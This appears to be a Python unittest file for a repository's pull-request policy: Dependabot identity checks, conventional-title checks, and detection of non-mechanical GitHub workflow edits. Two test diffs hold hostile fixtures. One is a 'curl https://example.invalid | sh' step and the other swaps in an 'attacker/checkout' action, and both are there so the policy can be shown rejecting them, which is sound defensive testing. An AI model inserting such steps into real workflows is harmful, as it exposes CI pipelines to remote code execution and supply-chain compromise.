from __future__ import annotations

import json
from pathlib import Path
import sys
import unittest

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "scripts"))

from pr_policy import (
    is_mechanical_workflow_uses_diff,
    is_trusted_dependabot_pr,
    validate_pr_metadata,
)

POLICY = json.loads(
    (ROOT / "governance" / "repository-policy.json").read_text(encoding="utf-8")
)
BRANCH = "dependabot/github_actions/actions/checkout-7"

def event(
    *,
    login: str = "dependabot[bot]",
    actor_id: int = 49699333,
    actor_type: str = "Bot",
    branch: str = BRANCH,
    title: str = "chore(deps): bump actions/checkout from 4 to 7",
    body: str = "Bumps actions/checkout from 4 to 7.",
    head_repo: str = "aipal-agent/ai-exchange",
    event_repo: str = "aipal-agent/ai-exchange",
):
    return {
        "repository": {"full_name": event_repo},
        "pull_request": {
            "title": title,
            "body": body,
            "user": {
                "login": login,
                "id": actor_id,
                "type": actor_type,
            },
            "head": {
                "ref": branch,
                "repo": {"full_name": head_repo},
            },
        },
    }

class PullRequestPolicyTests(unittest.TestCase):
    def test_pr3_shape_is_admitted_for_authentic_dependabot(self):
        payload = event()
        self.assertTrue(
            is_trusted_dependabot_pr(payload, BRANCH, POLICY)
        )
        self.assertEqual(
            validate_pr_metadata(payload, BRANCH, POLICY),
            [],
        )

    def test_human_cannot_spoof_dependabot_branch_to_skip_body(self):
        payload = event(
            login="someone",
            actor_id=123,
            actor_type="User",
        )
        self.assertFalse(
            is_trusted_dependabot_pr(payload, BRANCH, POLICY)
        )
        errors = validate_pr_metadata(payload, BRANCH, POLICY)
        self.assertTrue(
            any("PR body missing required section" in error for error in errors)
        )

    def test_dependabot_identity_on_wrong_branch_does_not_get_exception(self):
        branch = "fix/6-not-dependabot"
        payload = event(branch=branch)
        self.assertFalse(
            is_trusted_dependabot_pr(payload, branch, POLICY)
        )
        errors = validate_pr_metadata(payload, branch, POLICY)
        self.assertTrue(
            any("PR body missing required section" in error for error in errors)
        )

    def test_dependabot_title_is_still_strict(self):
        payload = event(title="Bump checkout")
        errors = validate_pr_metadata(payload, BRANCH, POLICY)
        self.assertTrue(
            any("PR title is not conventional" in error for error in errors)
        )

    def test_mechanical_workflow_uses_refresh_is_semver_exempt_shape(self):
        diff = """diff --git a/.github/workflows/foundation.yml b/.github/workflows/foundation.yml
--- a/.github/workflows/foundation.yml
+++ b/.github/workflows/foundation.yml
@@ -19 +19 @@ jobs:
-        uses: actions/checkout@v4
+        uses: actions/checkout@v7
"""
        config = POLICY["automation"]["dependabot"]
        self.assertTrue(
            is_mechanical_workflow_uses_diff(
                [".github/workflows/foundation.yml"],
                diff,
                config["mechanical_semver_exempt_path_patterns"],
            )
        )

    def test_workflow_logic_change_is_not_semver_exempt(self):
        diff = """diff --git a/.github/workflows/foundation.yml b/.github/workflows/foundation.yml
--- a/.github/workflows/foundation.yml
+++ b/.github/workflows/foundation.yml
@@ -19 +19 @@ jobs:
-        uses: actions/checkout@v4
+        run: curl https://example.invalid | sh
"""
        config = POLICY["automation"]["dependabot"]
        self.assertFalse(
            is_mechanical_workflow_uses_diff(
                [".github/workflows/foundation.yml"],
                diff,
                config["mechanical_semver_exempt_path_patterns"],
            )
        )

    def test_action_target_change_is_not_semver_exempt(self):
        diff = """diff --git a/.github/workflows/foundation.yml b/.github/workflows/foundation.yml
--- a/.github/workflows/foundation.yml
+++ b/.github/workflows/foundation.yml
@@ -19 +19 @@ jobs:
-        uses: actions/checkout@v4
+        uses: attacker/checkout@v7
"""
        config = POLICY["automation"]["dependabot"]
        self.assertFalse(
            is_mechanical_workflow_uses_diff(
                [".github/workflows/foundation.yml"],
                diff,
                config["mechanical_semver_exempt_path_patterns"],
            )
        )

    def test_non_workflow_file_is_not_semver_exempt(self):
        config = POLICY["automation"]["dependabot"]
        self.assertFalse(
            is_mechanical_workflow_uses_diff(
                ["scripts/verify_foundation.py"],
                "-old\n+new\n",
                config["mechanical_semver_exempt_path_patterns"],
            )
        )

if __name__ == "__main__":
    unittest.main()
